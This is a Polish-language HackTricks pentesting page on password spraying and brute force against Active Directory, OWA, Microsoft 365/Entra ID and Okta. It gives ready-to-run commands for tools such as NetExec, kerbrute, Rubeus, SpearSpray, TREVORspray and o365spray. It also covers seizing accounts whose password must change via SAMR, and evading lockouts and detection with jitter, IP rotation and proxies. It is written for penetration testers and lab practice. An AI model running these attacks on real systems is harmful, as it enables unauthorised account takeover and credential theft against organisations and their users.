# <span class="translation-source-anchor" id="password-spraying--brute-force"></span>Rozpylanie haseł / atak siłowy

{{#include ../../banners/hacktricks-training.md}}


## <span class="translation-source-anchor" id="password-spraying"></span>**Atak polegający na rozpylaniu haseł**

Po znalezieniu kilku **prawidłowych nazw użytkowników** możesz wypróbować **najczęściej używane hasła** (pamiętaj o zasadach dotyczących haseł obowiązujących w danym środowisku) dla każdego z odnalezionych użytkowników.\
**Domyślnie** **minimalna** **długość** **hasła** wynosi **7**.

Przydatne mogą być również listy popularnych nazw użytkowników: [https://github.com/insidetrust/statistically-likely-usernames](https://github.com/insidetrust/statistically-likely-usernames)

Pamiętaj, że **próba użycia kilku błędnych haseł może zablokować niektóre konta** (domyślnie po przekroczeniu 10 prób).

### <span class="translation-source-anchor" id="get-password-policy"></span>Pobieranie zasad dotyczących haseł

Jeśli masz dane uwierzytelniające użytkownika lub powłokę działającą jako użytkownik domeny, możesz **pobrać zasady dotyczące haseł za pomocą**:

```bash
# From Linux
crackmapexec <IP> -u 'user' -p 'password' --pass-pol

enum4linux -u 'username' -p 'password' -P <IP>

rpcclient -U "" -N 10.10.10.10;
rpcclient $>querydominfo

ldapsearch -h 10.10.10.10 -x -b "DC=DOMAIN_NAME,DC=LOCAL" -s sub "*" | grep -m 1 -B 10 pwdHistoryLength

# From Windows
net accounts

(Get-DomainPolicy)."SystemAccess" #From powerview
```

### <span class="translation-source-anchor" id="exploitation-from-linux-or-all"></span>Eksploatacja z systemu Linux (lub innych)

- Za pomocą **crackmapexec:**

```bash
crackmapexec smb <IP> -u users.txt -p passwords.txt
# Local Auth Spray (once you found some local admin pass or hash)
## --local-auth flag indicate to only try 1 time per machine
crackmapexec smb --local-auth 10.10.10.10/23 -u administrator -H 10298e182387f9cab376ecd08491764a0 | grep +
```

- Za pomocą **NetExec (następcy CME)** do ukierunkowanego, mało widocznego rozpylania haseł przez SMB/WinRM:

```bash
# Optional: generate a hosts entry to ensure Kerberos FQDN resolution
netexec smb <DC_IP> --generate-hosts-file hosts && cat hosts /etc/hosts | sudo sponge /etc/hosts

# Spray a single candidate password against harvested users over SMB
netexec smb <DC_FQDN> -u users.txt -p 'Password123!' \
  --continue-on-success --no-bruteforce --shares

# Validate a hit over WinRM (or use SMB exec methods)
netexec winrm <DC_FQDN> -u <username> -p 'Password123!' -x "whoami"

# Tip: sync your clock before Kerberos-based auth to avoid skew issues
sudo ntpdate <DC_FQDN>
```

- Za pomocą [**kerbrute**](https://github.com/ropnop/kerbrute) (Go)

```bash
# Password Spraying
./kerbrute_linux_amd64 passwordspray -d lab.ropnop.com [--dc 10.10.10.10] domain_users.txt Password123
# Brute-Force
./kerbrute_linux_amd64 bruteuser -d lab.ropnop.com [--dc 10.10.10.10] passwords.lst thoffman
```

- [**spray**](https://github.com/Greenwolf/Spray) _**(możesz określić liczbę prób, aby uniknąć blokady kont):**_<sup>[[3]](#references)</sup>

```bash
spray.sh -smb <targetIP> <usernameList> <passwordList> <AttemptsPerLockoutPeriod> <LockoutPeriodInMinutes> <DOMAIN>
```

- Za pomocą [**kerbrute**](https://github.com/TarlogicSecurity/kerbrute) (Python) — NIEZALECANE, CZASAMI NIE DZIAŁA<sup>[[2]](#references)</sup>

```bash
python kerbrute.py -domain jurassic.park -users users.txt -passwords passwords.txt -outputfile jurassic_passwords.txt
python kerbrute.py -domain jurassic.park -users users.txt -password Password123 -outputfile jurassic_passwords.txt
```

- Za pomocą modułu `scanner/smb/smb_login` **Metasploit**:

![Rozpylanie haseł — atak siłowy: za pomocą modułu scanner/smb/smb login w Metasploit](<../../images/image (745).png>)

- Za pomocą **rpcclient**:<sup>[[6]](#references)</sup>

```bash
# https://www.blackhillsinfosec.com/password-spraying-other-fun-with-rpcclient/
for u in $(cat users.txt); do
    rpcclient -U "$u%Welcome1" -c "getusername;quit" 10.10.10.10 | grep Authority;
done
```

#### <span class="translation-source-anchor" id="from-windows"></span>Z systemu Windows

- Za pomocą wersji [Rubeus](https://github.com/Zer1t0/Rubeus) z modułem brute:

```bash
# with a list of users
.\Rubeus.exe brute /users:<users_file> /passwords:<passwords_file> /domain:<domain_name> /outfile:<output_file>

# check passwords for all users in current domain
.\Rubeus.exe brute /passwords:<passwords_file> /outfile:<output_file>
```

- Za pomocą [**Invoke-DomainPasswordSpray**](https://github.com/dafthack/DomainPasswordSpray/blob/master/DomainPasswordSpray.ps1) (domyślnie może wygenerować użytkowników domeny, pobrać z domeny zasady dotyczące haseł i ograniczyć liczbę prób zgodnie z nimi):<sup>[[4]](#references)</sup>

```bash
Invoke-DomainPasswordSpray -UserList .\users.txt -Password 123456 -Verbose
```

- Za pomocą [**Invoke-SprayEmptyPassword.ps1**](https://github.com/S3cur3Th1sSh1t/Creds/blob/master/PowershellScripts/Invoke-SprayEmptyPassword.ps1)

```
Invoke-SprayEmptyPassword
```

### <span class="translation-source-anchor" id="identify-and-take-over-password-must-change-at-next-logon-accounts-samr"></span>Identyfikowanie i przejmowanie kont z ustawieniem „Hasło musi zostać zmienione przy następnym logowaniu” (SAMR)

Mało widoczna technika polega na próbie zalogowania się przy użyciu nieszkodliwego/pustego hasła i wykryciu kont zwracających STATUS_PASSWORD_MUST_CHANGE. Oznacza to, że hasło zostało wymuszenie wygaszone i można je zmienić bez znajomości poprzedniego.<sup>[[9]](#references)[[10]](#references)</sup>

Workflow:
- Wylicz użytkowników (atak siłowy na RID za pośrednictwem SAMR), aby utworzyć listę celów:

{{#ref}}
../../network-services-pentesting/pentesting-smb/rpcclient-enumeration.md
{{#endref}}

```bash
# NetExec (null/guest) + RID brute to harvest users
netexec smb <dc_fqdn> -u '' -p '' --rid-brute | awk -F'\\\\| ' '/SidTypeUser/ {print $3}' > users.txt
```

- Spróbuj pustego hasła i kontynuuj po trafieniach, aby przechwycić konta, których hasło musi zostać zmienione przy następnym logowaniu:

```bash
# Will show valid, lockout, and STATUS_PASSWORD_MUST_CHANGE among results
netexec smb <DC.FQDN> -u users.txt -p '' --continue-on-success
```

- Dla każdego trafienia zmień hasło za pomocą SAMR i modułu NetExec (stare hasło nie jest potrzebne, gdy ustawiono opcję „musi zostać zmienione”):

```bash
# Strong complexity to satisfy policy
env NEWPASS='P@ssw0rd!2025#' ; \
netexec smb <DC.FQDN> -u <User> -p '' -M change-password -o NEWPASS="$NEWPASS"

# Validate and retrieve domain password policy with the new creds
netexec smb <DC.FQDN> -u <User> -p "$NEWPASS" --pass-pol
```

Uwagi operacyjne:
- Przed operacjami opartymi na protokole Kerberos zsynchronizuj zegar hosta z kontrolerem domeny (DC): `sudo ntpdate <dc_fqdn>`.
- [+] bez (Pwn3d!) w niektórych modułach (np. RDP/WinRM) oznacza, że dane logowania są prawidłowe, ale konto nie ma uprawnień do logowania interaktywnego.

## <span class="translation-source-anchor" id="brute-force"></span>Atak siłowy

```bash
legba kerberos --target 127.0.0.1 --username admin --password wordlists/passwords.txt --kerberos-realm example.org
```

### <span class="translation-source-anchor" id="kerberos-pre-auth-spraying-with-ldap-targeting-and-pso-aware-throttling-spearspray"></span>Rozpylanie haseł oparte na wstępnym uwierzytelnianiu Kerberos z kierowaniem przez LDAP i ograniczaniem szybkości uwzględniającym PSO (SpearSpray)

Rozpylanie oparte na wstępnym uwierzytelnianiu Kerberos generuje mniej szumu niż próby SMB/NTLM/LDAP bind i lepiej uwzględnia zasady blokowania kont w AD. SpearSpray łączy kierowanie przez LDAP, silnik wzorców i świadomość zasad (zasady domeny + PSO + margines dla badPwdCount), aby precyzyjnie i bezpiecznie rozpowszechniać hasła. Może też oznaczać przejęte podmioty zabezpieczeń w Neo4j, aby ułatwić wyznaczanie ścieżek w BloodHound.<sup>[[1]](#references)</sup>

Najważniejsze informacje:
- Wykrywanie użytkowników LDAP z obsługą stronicowania i LDAPS, opcjonalnie z użyciem niestandardowych filtrów LDAP.
- Filtrowanie uwzględniające zasady blokowania kont w domenie i PSO, aby pozostawić konfigurowalny margines prób (próg) i uniknąć blokowania użytkowników.
- Weryfikacja wstępnego uwierzytelniania Kerberos z użyciem szybkich powiązań gssapi (na kontrolerach domeny generuje zdarzenia 4768/4771 zamiast 4625).
- Generowanie haseł na podstawie wzorców, osobno dla każdego użytkownika, z użyciem zmiennych takich jak imiona i wartości czasowe wyliczane na podstawie pwdLastSet danego użytkownika.
- Kontrola przepustowości z użyciem wątków, losowych opóźnień i maksymalnej liczby żądań na sekundę.
- Opcjonalna integracja z Neo4j w celu oznaczania przejętych użytkowników na potrzeby BloodHound.

Podstawowe użycie i wykrywanie:

```bash
# List available pattern variables
spearspray -l

# Basic run (LDAP bind over TCP/389)
spearspray -u pentester -p Password123 -d fabrikam.local -dc dc01.fabrikam.local

# LDAPS (TCP/636)
spearspray -u pentester -p Password123 -d fabrikam.local -dc dc01.fabrikam.local --ssl
```

Kierowanie i kontrola wzorców:

```bash
# Custom LDAP filter (e.g., target specific OU/attributes)
spearspray -u pentester -p Password123 -d fabrikam.local -dc dc01.fabrikam.local \
  -q "(&(objectCategory=person)(objectClass=user)(department=IT))"

# Use separators/suffixes and an org token consumed by patterns via {separator}/{suffix}/{extra}
spearspray -u pentester -p Password123 -d fabrikam.local -dc dc01.fabrikam.local -sep @-_ -suf !? -x ACME
```

Kontrola dyskrecji i bezpieczeństwa:

```bash
# Control concurrency, add jitter, and cap request rate
spearspray -u pentester -p Password123 -d fabrikam.local -dc dc01.fabrikam.local -t 5 -j 3,5 --max-rps 10

# Leave N attempts in reserve before lockout (default threshold: 2)
spearspray -u pentester -p Password123 -d fabrikam.local -dc dc01.fabrikam.local -thr 2
```

Rozszerzanie danych Neo4j/BloodHound:

```bash
spearspray -u pentester -p Password123 -d fabrikam.local -dc dc01.fabrikam.local -nu neo4j -np bloodhound --uri bolt://localhost:7687
```

Przegląd systemu wzorców (patterns.txt):

```text
# Example templates consuming per-user attributes and temporal context
{name}{separator}{year}{suffix}
{month_en}{separator}{short_year}{suffix}
{season_en}{separator}{year}{suffix}
{samaccountname}
{extra}{separator}{year}{suffix}
```

Dostępne zmienne to między innymi:
- {name}, {samaccountname}
- Temporalne na podstawie pwdLastSet (lub whenCreated) każdego użytkownika: {year}, {short_year}, {month_number}, {month_en}, {season_en}
- Funkcje pomocnicze do tworzenia ciągów i token organizacji: {separator}, {suffix}, {extra}

Uwagi operacyjne:
- Preferuj zapytania do emulatora PDC za pomocą -dc, aby odczytać najbardziej wiarygodne wartości badPwdCount i informacje związane z zasadami.
- Reset badPwdCount następuje przy kolejnej próbie po upływie okna obserwacji; korzystaj z progu i czasu, aby zachować bezpieczeństwo.
- Próby uwierzytelniania wstępnego Kerberos są widoczne w telemetrii kontrolerów domeny jako zdarzenia 4768/4771; używaj losowych opóźnień i ograniczania częstotliwości, aby się wtopić.

> Wskazówka: domyślny rozmiar strony LDAP w SpearSpray wynosi 200; w razie potrzeby zmień go za pomocą -lps.

## <span class="translation-source-anchor" id="outlook-web-access"></span>Outlook — dostęp w sieci Web

Istnieje wiele narzędzi do **rozpylania haseł w Outlooku**.

- Za pomocą [MSF Owa_login](https://www.rapid7.com/db/modules/auxiliary/scanner/http/owa_login/)
- za pomocą [MSF Owa_ews_login](https://www.rapid7.com/db/modules/auxiliary/scanner/http/owa_ews_login/)
- Za pomocą [Ruler](https://github.com/sensepost/ruler) (niezawodne!)<sup>[[5]](#references)</sup>
- Za pomocą [DomainPasswordSpray](https://github.com/dafthack/DomainPasswordSpray) (PowerShell)
- Za pomocą [MailSniper](https://github.com/dafthack/MailSniper) (PowerShell)

Aby użyć dowolnego z tych narzędzi, potrzebujesz listy użytkowników oraz jednego hasła lub krótkiej listy haseł do rozpylania.

```bash
./ruler-linux64 --domain reel2.htb -k brute --users users.txt --passwords passwords.txt --delay 0 --verbose
    [x] Failed: larsson:Summer2020
    [x] Failed: cube0x0:Summer2020
    [x] Failed: a.admin:Summer2020
    [x] Failed: c.cube:Summer2020
    [+] Success: s.svensson:Summer2020
```

## <span class="translation-source-anchor" id="microsoft-365--entra-id"></span>Microsoft 365 / identyfikator Entra

W przypadku rozpylania haseł w chmurze najpierw ustal, czy dzierżawa jest **zarządzana**, **sfederowana** czy **hybrydowa**, ponieważ punkt końcowy i zachowanie mechanizmu blokady mogą różnić się od tych w lokalnym AD. W Microsoft Entra funkcja **Smart Lockout** zmienia sposób, w jaki kolejne próby zużywają limit blokady:<sup>[[7]](#references)</sup>

- Ponowne użycie **tego samego błędnego hasła** nie powoduje dalszego zwiększania licznika blokady, ale próbowanie **nowych kandydatów** już tak.
- Lokalizacje **znane** i **nieznane** mają **oddzielne** liczniki.
- Dzierżawy korzystające z **uwierzytelniania przekazywanego (PTA)** nie korzystają ze śledzenia skrótów błędnych haseł, dlatego należy traktować je podobnie jak klasyczne cele podatne na blokadę.

W praktyce rozpylaj **jedno hasło na rundę**, zachowuj odpowiednio długie przerwy między rundami i wybieraj narzędzia, które potrafią wykryć rzeczywisty przepływ uwierzytelniania dzierżawy przed wysłaniem prób.

- Za pomocą [**TREVORspray**](https://github.com/blacklanternsecurity/TREVORspray) możesz przeprowadzić rekonesans dzierżawy, wykryć `token_endpoint`, rozpylając hasła przez `msol`/`adfs`/`owa`/`okta`, oraz kierować ruch przez wiele wyjściowych adresów IP:

```bash
# Enumerate tenant info, autodiscover, and the token endpoint
trevorspray --recon corp.com

# Spray against the discovered token endpoint with delay/jitter
trevorspray -u users.txt -p 'Winter2025!' \
  --url https://login.windows.net/<tenant-id>/oauth2/token \
  --delay 5 --jitter 3 --lockout-delay 60

# Round-robin between multiple SSH egress points
trevorspray -u users.txt -p 'Winter2025!' \
  --url https://login.windows.net/<tenant-id>/oauth2/token \
  --ssh root@1.2.3.4 root@4.3.2.1 --delay 5
```

- Za pomocą [**Spray365**](https://github.com/MarkoH17/Spray365) możesz wcześniej przygotować wznawialny **plan wykonania**, losować kolejność uwierzytelniania i wymusić **minimalne opóźnienie dla każdego użytkownika** , aby pozostać poza oknem blokady:

```bash
# Generate a plan with shuffled auth order and a per-user minimum delay
python3 spray365.py generate normal -ep plan.s365 -d corp.com \
  -u users.txt -pf passwords.txt --delay 30 -mD 1800 \
  -S -rUA

# Execute the plan and abort after observing several lockouts
python3 spray365.py spray -ep plan.s365 -l 5
```

- Za pomocą [**o365spray**](https://github.com/0xZDH/o365spray) możesz zweryfikować dzierżawcę, wyliczyć użytkowników przy użyciu modułów takich jak `onedrive` oraz przeprowadzić rozpylanie haseł za pośrednictwem `oauth2` lub `adfs`, zachowując zasadę **jednej próby na użytkownika** w każdym oknie blokady. Jeśli masz już API FireProx, przekaż je za pomocą `--proxy-url`, aby rozdzielić adresy IP źródłowe:

```bash
o365spray --validate --domain corp.com
o365spray --enum -U users.txt --domain corp.com --enum-module onedrive
o365spray --spray -U valid.txt -P passwords.txt --count 1 --lockout 15 --domain corp.com
```

Najnowsze techniki stosowane przez operatorów również ewoluują w kierunku **rozproszonego rozpylania haseł z chmury**. [**TeamFiltration**](https://github.com/Flangvik/TeamFiltration) obsługuje przedziały czasowe, tasowanie haseł, rozpylanie haseł w ADFS/M365 oraz automatyczną eksfiltrację danych po uwierzytelnieniu. W niedawnych atakach wykorzystywano również **interfejs API Microsoft Teams** do enumeracji kont oraz **rotację regionów AWS** , aby rozpraszać fale rozpylania haseł między różnymi lokalizacjami geograficznymi<sup>[[8]](#references)</sup>.

## Google

- [https://github.com/ustayready/CredKing/blob/master/credking.py](https://github.com/ustayready/CredKing/blob/master/credking.py)

## Okta

- [https://github.com/ustayready/CredKing/blob/master/credking.py](https://github.com/ustayready/CredKing/blob/master/credking.py)
- [https://github.com/Rhynorater/Okta-Password-Sprayer](https://github.com/Rhynorater/Okta-Password-Sprayer)
- [https://github.com/knavesec/CredMaster](https://github.com/knavesec/CredMaster)

## <span class="translation-source-anchor" id="references"></span>Źródła

- [1] [SpearSpray – ulepszanie rozpylania haseł w usłudze Active Directory dzięki informacjom o użytkownikach](https://github.com/sikumy/spearspray)
- [2] [TarlogicSecurity/kerbrute – łamanie zabezpieczeń Kerberos metodą brute force za pomocą Impacket (Python)](https://github.com/TarlogicSecurity/kerbrute)
- [3] [Spray – narzędzie do rozpylania haseł w celu uzyskiwania dostępu do poświadczeń Active Directory](https://github.com/Greenwolf/Spray)
- [4] [Rozpylanie haseł w usłudze Active Directory](https://ired.team/offensive-security-experiments/active-directory-kerberos-abuse/active-directory-password-spraying)
- [5] [Rozpylanie haseł w Outlook Web Access: zdalna powłoka](https://www.ired.team/offensive-security/initial-access/password-spraying-outlook-web-access-remote-shell)
- [6] [Rozpylanie haseł i inne zabawy z RPCCLIENT](https://www.blackhillsinfosec.com/?p=5296)
- [7] [Inteligentna blokada Microsoft Entra](https://learn.microsoft.com/en-us/entra/identity/authentication/howto-password-smart-lockout)
- [8] [Proofpoint: atakujący uruchamiają TeamFiltration — kampania przejmowania kont](https://www.proofpoint.com/us/blog/threat-insight/attackers-unleash-teamfiltration-account-takeover-campaign)
- [9] [HTB Sendai – 0xdf: od rozpylania haseł przez gMSA po DA/SYSTEM](https://0xdf.gitlab.io/2025/08/28/htb-sendai.html)
- [10] [HTB: Baby — anonimowy LDAP → rozpylanie haseł → SeBackupPrivilege → administrator domeny](https://0xdf.gitlab.io/2025/09/19/htb-baby.html)

{{#include ../../banners/hacktricks-training.md}}
